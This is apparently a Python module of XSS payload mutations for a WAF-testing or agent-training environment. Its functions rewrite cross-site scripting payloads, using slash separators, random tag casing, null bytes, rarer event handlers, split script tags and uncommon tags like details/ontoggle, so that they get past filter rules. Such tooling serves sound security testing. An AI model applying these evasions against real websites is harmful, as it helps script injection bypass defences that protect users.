"""
XSS-specific mutations.

These exploit how forgiving HTML parsers are: browsers happily run script from
weird tags, odd spacing, and slash-separated attributes that WAF regexes miss.
"""

from __future__ import annotations

import random
import re


def slash_instead_of_space(payload: str, rng: random.Random) -> str:
    """Use `/` where a tag expects a space:  <svg onload=  ->  <svg/onload=.

    Browsers treat `/` as an attribute separator inside a tag; many rules look
    for `tag\\s+onload` and miss the slash variant."""
    return re.sub(r"(<\s*\w+)\s+", r"\1/", payload)


def tag_case_break(payload: str, rng: random.Random) -> str:
    """Randomly case the tag name:  <script> -> <ScRiPt>.

    Weak vs. lowercasing WAFs (good for the agent to learn), strong vs. naive ones."""
    def flip(m: re.Match) -> str:
        return "".join(c.upper() if rng.random() < 0.5 else c for c in m.group(0))

    return re.sub(r"</?\s*\w+", flip, payload)


def insert_null_byte(payload: str, rng: random.Random) -> str:
    """Insert a NULL/format char inside the tag name:  <script> -> <scr\\x00ipt>.

    Some parsers ignore the byte and still run the script; some regexes break."""
    m = re.search(r"<\s*(\w{3,})", payload)
    if not m:
        return payload
    word = m.group(1)
    mid = m.start(1) + len(word) // 2
    return payload[:mid] + "\x00" + payload[mid:]


def event_handler_swap(payload: str, rng: random.Random) -> str:
    """Swap one event handler for a less-commonly-filtered one:
    onerror -> onpointerenter, onload -> onanimationstart, etc."""
    swaps = {
        "onerror": "onpointerenter",
        "onload": "onanimationstart",
        "onmouseover": "onpointerover",
        "onclick": "onpointerdown",
    }
    for old, new in swaps.items():
        if old in payload.lower():
            return re.sub(old, new, payload, flags=re.IGNORECASE, count=1)
    return payload


def split_script_tag(payload: str, rng: random.Random) -> str:
    """Break the literal `<script` token:  <script>  ->  <scr<x>ipt>.

    The exact mechanics depend on the sink, but the regex `<\\s*script` no longer
    matches. Demonstrates token-splitting as an evasion class."""
    return re.sub(r"<\s*script", "<scr<x>ipt", payload, flags=re.IGNORECASE, count=1)


# --- extended action space (see registry.EXTENDED_MUTATIONS) ---------------

def alt_tag_vector(payload: str, rng: random.Random) -> str:
    """Rebuild the XSS using an UNCOMMON tag + event handler:
    <img onerror=alert(1)>  ->  <details open ontoggle=alert(1)>.

    Many rules enumerate the *common* tags (img/svg/iframe/body) and the *common*
    handlers (onerror/onload); uncommon ones like details/ontoggle slip through
    while still executing in a browser."""
    m = re.search(r"(alert|prompt|confirm)\s*\([^)]*\)", payload, re.IGNORECASE)
    sink = m.group(0) if m else "alert(1)"
    tag, evt, extra = rng.choice([
        ("details", "ontoggle", "open "),
        ("marquee", "onstart", ""),
        ("video", "onloadstart", ""),
        ("xss", "onpointerover", "style=display:block "),
    ])
    return f"<{tag} {extra}{evt}={sink}>"
